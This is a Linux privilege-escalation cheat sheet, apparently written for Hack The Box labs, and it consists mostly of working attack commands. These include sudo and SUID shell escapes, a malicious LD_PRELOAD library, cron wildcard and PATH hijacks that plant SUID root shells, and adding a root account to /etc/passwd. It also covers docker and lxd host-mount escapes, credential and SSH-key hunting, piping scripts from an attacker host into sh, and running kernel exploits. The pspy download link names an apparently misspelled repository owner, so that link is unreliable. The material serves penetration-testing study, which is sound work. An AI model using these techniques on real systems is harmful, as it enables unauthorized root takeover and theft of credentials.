# 05 — Linux Privilege Escalation

Goal: go from a low-privileged shell to `root` (and read `/root/root.txt`). Work **manual + automated in parallel** — automated tools highlight candidates, you still verify and exploit them.

---

## 1. First 60 Seconds

```bash
id; whoami; hostname; pwd
uname -a; cat /etc/os-release; cat /proc/version
sudo -l 2>/dev/null
env; echo "$PATH"
ls -la; ls -la /home /opt /tmp /var/tmp /dev/shm 2>/dev/null
ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null
ps aux --sort=-%cpu | head -n 20
cat /etc/passwd
ls -la /etc/cron* /var/spool/cron/crontabs 2>/dev/null
```

Save these to a notes file: `(id; uname -a; sudo -l; cat /etc/passwd) | tee /tmp/enum0.txt`.

---

## 2. Automated Enumeration

Serve the tools from your Kali, then pull them onto the target.

```bash
# On attacker: prepare tools
mkdir -p ~/tools/linux
curl -fsSL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o ~/tools/linux/linpeas.sh
# pspy64: download from https://github.com/DominicBreard/pspy/releases
# linux-exploit-suggester: https://github.com/The-Z-Labs/linux-exploit-suggester
cd ~/tools/linux && serve 8000
```

On target:

```bash
cd /tmp
curl -s http://$LHOST:8000/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a 2>/dev/null | tee /tmp/linpeas.out | less -R
```

Other options:

```bash
# Direct pipe (no file saved)
curl -s http://$LHOST:8000/linpeas.sh | sh

# pspy — watch processes/cron jobs
curl -s http://$LHOST:8000/pspy64 -o pspy64 && chmod +x pspy64
./pspy64 -pf -i 1000

# linux-exploit-suggester
curl -s http://$LHOST:8000/les.sh -o les.sh && chmod +x les.sh && ./les.sh

# linenum / unix-privesc-check (if present)
./linenum.sh -t -r /tmp/linenum.out
./unix-privesc-check standard
```

**What to prioritize from linpeas:** red/yellow `sudo -l`, SUID/SGID unusual binaries, `capabilities`, writable cron scripts, passwords in configs/history, credentials in env vars, `docker`/`lxd` group, writable `/etc/passwd`, SSH keys, recently modified files, and kernel version suggestions.

---

## 3. Sudo Misconfigurations

```bash
sudo -l
# If a password is needed and known:
echo "$P" | sudo -S -l
```

Look for: `NOPASSWD`, `(ALL)`, specific binaries, `SETENV`, `env_keep`, wildcards, `sudoedit`.

### GTFOBins — common `sudo` escapes

Reference: https://gtfobins.github.io/ (check every binary from `sudo -l`).

```bash
sudo vim -c ':!/bin/sh'
sudo vi -c ':!/bin/sh'
sudo less /etc/passwd              # then type: !/bin/sh
sudo more /etc/passwd              # then type: !/bin/sh
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo python3 -c 'import os; os.system("/bin/sh")'
sudo perl -e 'exec "/bin/sh";'
sudo php -r 'system("/bin/sh");'
sudo env /bin/sh
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
sudo bash
sudo sh
```

Wildcard / argument tricks: if `sudo` allows a command whose arguments you control, consult GTFOBins for that binary (e.g., `tar`, `rsync`, `zip`, `find`, `vim`, `nmap`, `git`, `ssh`, `less`, `man`, `ftp`, `nano`, `cp`).

**Version-specific sudo bugs:**
- CVE-2019-14287: sudo < 1.8.28 with `(ALL, !root)` → `sudo -u#-1 /bin/bash`.
- CVE-2021-3156 (Baron Samedit): sudo 1.8.31/1.9.5p1 and related heap overflow; use `searchsploit sudo 1.8.31` / `CVE-2021-3156` PoC. Check `sudo --version`.
- CVE-2023-22809 (sudoedit, sudo < 1.9.12p2): if `sudoedit`/`sudo -e` is allowed, control `EDITOR`/`VISUAL` with `--` trick to edit arbitrary files:
  ```bash
  EDITOR='vim -- /etc/sudoers' sudoedit -e /tmp/allowed_file
  ```

### Sudo `env_keep` + LD_PRELOAD

If `sudo -l` shows `env_keep+=LD_PRELOAD` (or `LD_LIBRARY_PATH`):

```bash
cat > /tmp/evil.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void init() {
    setuid(0); setgid(0);
    system("/bin/bash");
}
EOF
gcc -shared -fPIC /tmp/evil.c -o /tmp/evil.so
sudo LD_PRELOAD=/tmp/evil.so /usr/bin/<any-allowed-binary>
```

For `LD_LIBRARY_PATH`, compile a malicious shared library with the same name as one used by the allowed binary and place it in `/tmp`.

---

## 4. SUID / SGID Binaries

```bash
find / -perm -4000 -type f 2>/dev/null | sort
find / -perm -2000 -type f 2>/dev/null | sort
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null
```

For every unusual binary:
1. Check GTFOBins (https://gtfobins.github.io/ → SUID section).
2. Run `strings <binary>` and `ltrace`/`strace` to understand custom binaries.
3. Check version for known CVEs.

Common GTFOBins SUID escapes:

```bash
./bash -p
./find . -exec /bin/sh -p \; -quit
./vim -c ':!/bin/sh'         # then inside: :!/bin/sh
./less /etc/passwd           # then: !/bin/sh
./python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
./perl -e 'exec "/bin/sh";'
./nmap --interactive          # old nmap builds only; check GTFOBins
./cp /etc/shadow /tmp/shadow-readable   # if SUID cp: copy anything read-only root file
./env /bin/sh -p
```

Custom SUID binary analysis:

```bash
file /usr/local/bin/unknown
strings -a /usr/local/bin/unknown | less
ltrace ./unknown
strace -f ./unknown
```

If SUID `cp`/`mv`/editor exists, think about **writing** to `/etc/passwd`, `/etc/cron.d`, or `/root/.ssh/authorized_keys` rather than only reading.

---

## 5. Capabilities

```bash
getcap -r / 2>/dev/null
```

Useful capabilities (GTFOBins has per-binary capability sections):

| Capability | Abuse |
|---|---|
| `cap_setuid+ep` (e.g., on python/perl/php) | Set UID to 0 and spawn shell: `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'` |
| `cap_dac_read_search+ep` | Read any file (e.g., `/etc/shadow`, `/root/root.txt` via tar/cp tricks) |
| `cap_dac_override+ep` | Write any file → e.g., edit `/etc/passwd` or `/etc/sudoers` |
| `cap_sys_admin+ep` | Mount filesystems / container escapes |
| `cap_sys_ptrace+ep` | Inject into a root process (advanced) |
| `cap_net_raw+ep` | Packet capture, maybe ARP spoofing |

Example: `getcap -r /` shows `/usr/bin/python3.8 = cap_setuid+ep`:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

---

## 6. Cron Jobs & Timers

```bash
crontab -l
ls -la /etc/cron* /var/spool/cron /var/spool/cron/crontabs 2>/dev/null
cat /etc/crontab /etc/cron.d/* 2>/dev/null
cat /etc/cron.daily/* /etc/cron.hourly/* 2>/dev/null
systemctl list-timers --all 2>/dev/null
```

Watch for jobs that run **as root** and execute scripts/binaries you can write:

```bash
# Run pspy64 while waiting for the job, or inspect:
ls -la /path/to/script-from-cron
```

### If a root cron runs a writable script

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /writable/script.sh
# wait, then:
/tmp/rootbash -p
```

Or inject a reverse shell directly.

### Wildcard injection (e.g., root cron runs `tar *` in a writable dir)

```bash
cd /writable/dir
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > exploit.sh
chmod +x exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
# wait for cron, then run /tmp/rootbash -p
```

Similar wildcard abuses exist for `chown`, `chmod`, `rsync` — look at the exact command line in `/etc/crontab` and adapt.

### PATH hijacking in cron

If a root cron/script calls a binary without an absolute path (e.g., `tar`, `backup`, `service`) and a directory in `PATH` or the script's cwd is writable:

```bash
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod +s /tmp/rootbash' > /writable/dir/tar
chmod +x /writable/dir/tar
# ensure the writable dir appears in PATH used by the job
```

---

## 7. Writable Files, PATH & Environment

```bash
# Writable directories/files outside /tmp
find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev|tmp)'
find / -writable -type f 2>/dev/null | grep -vE '^/(proc|sys|dev|tmp)' | head -n 100
ls -la /etc/passwd /etc/shadow /etc/sudoers 2>/dev/null
```

Interesting writable targets: service scripts, web app code (inject a shell as the web user or root), `/etc/passwd` (append root user), `/etc/cron.d/*`, `/opt` scripts, `.bashrc` of a root user (if a root process/session loads it), `authorized_keys`.

**If `/etc/passwd` is writable:**

```bash
openssl passwd -6 'Passw0rd!'        # or: openssl passwd -1 'Passw0rd!'
echo 'hacker:<HASH>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

**PATH hijacking for SUID binaries / services:** if a SUID binary calls another binary by relative name (check `strings`), put a malicious copy earlier in `PATH`:

```bash
export PATH=/tmp:$PATH
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/<called-binary>
chmod +x /tmp/<called-binary>
```

**Shell environment files:** `env`, `/proc/self/environ`, and writable rc files.

---

## 8. Groups & Group-Granted Access

```bash
id
# Check for: docker, lxd, lxc, disk, adm, shadow, staff, sudo, wheel, video
```

| Group | Abuse |
|---|---|
| `docker` | Mount host filesystem in a container and read/write as root: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` (if no alpine, use any local image; or `docker run -v /:/mnt --rm -it ubuntu bash`). If only the Docker socket is writable: `docker -H unix:///var/run/docker.sock ...` |
| `lxd` / `lxc` | Import a minimal image as a privileged container and mount host `/` (see below) |
| `disk` | Raw block device access → `debugfs /dev/sdaX` or `debugfs -R 'cat /etc/shadow' /dev/sdaX` |
| `adm` | Read system logs (`/var/log`) — look for passwords, tokens, cron output |
| `shadow` | Read `/etc/shadow` (`cat /etc/shadow`) → crack hashes (`hashcat -m 1800` for sha512crypt) |
| `video` | Access to framebuffer/screen capture (rare) |
| `staff` | Writable `/usr/local` on some distros |

**LXD quick recipe** (needs an image tar; e.g., `alpine.tar.gz` from your tools or build with `lxc image export`):

```bash
lxc image import alpine.tar.gz --alias alpine
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
# inside container:
chroot /mnt/root /bin/bash -p   # or cat /mnt/root/root/root.txt
```

---

## 9. NFS `no_root_squash` (Remote → Local Root)

See [03-services.md §7](03-services.md). Summary:

```bash
# attacker
sudo mount -t nfs -o vers=3,nolock $TARGET:/share /mnt/nfs
sudo cp /bin/bash /mnt/nfs/rootbash
sudo chown root:root /mnt/nfs/rootbash
sudo chmod 4755 /mnt/nfs/rootbash
# target
/share/rootbash -p
```

---

## 10. Credential & Secret Hunting

```bash
# Shell history and common files
cat ~/.bash_history ~/.zsh_history ~/.mysql_history ~/.viminfo ~/.git-credentials 2>/dev/null
ls -la ~/.ssh ~/.config ~/.local/share 2>/dev/null

# Grep configs and source for secrets
grep -RInE 'password|passwd|pass=|secret|api[_-]?key|token|DB_' /var/www /opt /home /etc 2>/dev/null | head -n 100

# Common credential files
find / -name "id_rsa" -o -name "id_ed25519" -o -name "*.kdbx" -o -name "*.ovpn" -o -name "wp-config.php" -o -name ".env" 2>/dev/null

# Backups / notes / scripts
find / -name "*.txt" -o -name "*.bak" -o -name "*.old" -o -name "*.sql" -o -name "*.zip" 2>/dev/null | grep -vE '^/(proc|sys|usr/share|usr/lib)' | head -n 100

# Mail
ls -la /var/mail /var/spool/mail 2>/dev/null; cat /var/mail/* 2>/dev/null
```

Other places: environment variables of running processes (`/proc/<pid>/environ` if readable), web app configs (`config.php`, `.env`, `settings.py`, `web.config`), database dumps, Docker compose files, `.git` repos on the host, `/var/backups`, `/opt` vendor files, world-readable home directories.

Reuse every password found: `su <user>`, `sudo -u <user>`, SSH, web panels, databases.

---

## 11. Running Services, Sockets & Containers

```bash
ss -tulpn
ps aux
cat /proc/net/tcp
find / -type s 2>/dev/null | head -n 50     # unix sockets
systemctl list-units --type=service --state=running 2>/dev/null
ls -la /etc/systemd/system/ 2>/dev/null
```

- Look for root-owned services in writable directories, custom daemons listening on localhost, and binaries/scripts with weak permissions.
- Unix sockets owned by root but writable by your user? Research the service (e.g., Docker socket, `supervisord` socket) for an API that executes commands.
- `tmux`/`screen` sessions owned by root? Check `/tmp/tmux-*` and sockets: hijack an existing session if permissions allow.

**Container check:**

```bash
ls -la /.dockerenv 2>/dev/null; cat /proc/1/cgroup | head
mount | head -n 20
capsh --print 2>/dev/null
```

If inside a container, look for mounted host paths, the Docker socket (`/var/run/docker.sock`), and `CAP_SYS_ADMIN`; escape research depends on the container runtime.

---

## 12. Kernel Exploits (Last Resort, High Value)

Kernel exploits can crash the target — try config-based privesc first. On HTB, kernel exploits usually come from a clearly old kernel version; verify the CVE and the target's build.

```bash
uname -a
cat /etc/os-release
./les.sh
searchsploit linux kernel <version>
```

Common Linux privesc CVEs to recognize:

| CVE | Target | Notes |
|---|---|---|
| CVE-2022-0847 Dirty Pipe | Linux 5.8 – 5.16.11 | Overwrite read-only files; check kernel version |
| CVE-2021-4034 PwnKit | `pkexec` (polkit) 0.105 / many distros | `searchsploit pkexec`; SUID pkexec often present on Ubuntu/Debian |
| CVE-2021-3156 Baron Samedit | sudo heap overflow | Check `sudo --version` |
| CVE-2019-14287 | sudo `-u#-1` policy bypass | sudo < 1.8.28 with `(ALL, !root)` rule |
| CVE-2023-2640 / CVE-2023-32629 GameOver(lay) | OverlayFS on Ubuntu | Kernel 6.2 / 6.5 Ubuntu kernels; check distro |
| CVE-2023-4911 Looney Tunables | glibc ld.so | glibc 2.34+ on Debian 12/13, Ubuntu 22.04/23.04 |
| CVE-2016-5195 Dirty COW | Linux < 4.8.3 | Very old kernels only |
| CVE-2022-2588 / CVE-2022-32250 | Netfilter / nftables | Requires unprivileged user namespaces |
| CVE-2024-1086 | nf_tables | Kernel 5.14–6.6, userns; check public exploit compatibility |

Workflow for any kernel exploit:

```bash
searchsploit "linux kernel 5.15"
searchsploit -m <EDB-ID>
# read the code; check kernel/distro/arch requirements
gcc exploit.c -o exploit && chmod +x exploit && ./exploit
```

If the exploit fails or panics the machine, reset the box from the HTB panel and go back to config-based enumeration.

---

## 13. Linux Privesc Checklist (Order of Attack)

- [ ] `id`, `hostname`, `uname -a`, `os-release`, `env`
- [ ] `sudo -l` (all entries) → GTFOBins + version checks
- [ ] SUID/SGID unusual binaries → GTFOBins/strings/ltrace
- [ ] `getcap -r /`
- [ ] Cron files, timers, `pspy` output, writable scripts
- [ ] Writable files/dirs owned by root; `/etc/passwd` writable?
- [ ] Group rights: docker, lxd, disk, adm, shadow
- [ ] NFS exports (`no_root_squash`)
- [ ] Credentials in history, configs, source, backups, mail, env
- [ ] Running services/sockets, root processes, container environment
- [ ] Kernel version → CVE check (only if config paths exhausted)
- [ ] Root flag: `cat /root/root.txt`; save proof in notes

Next: [06-windows-privesc.md](06-windows-privesc.md)
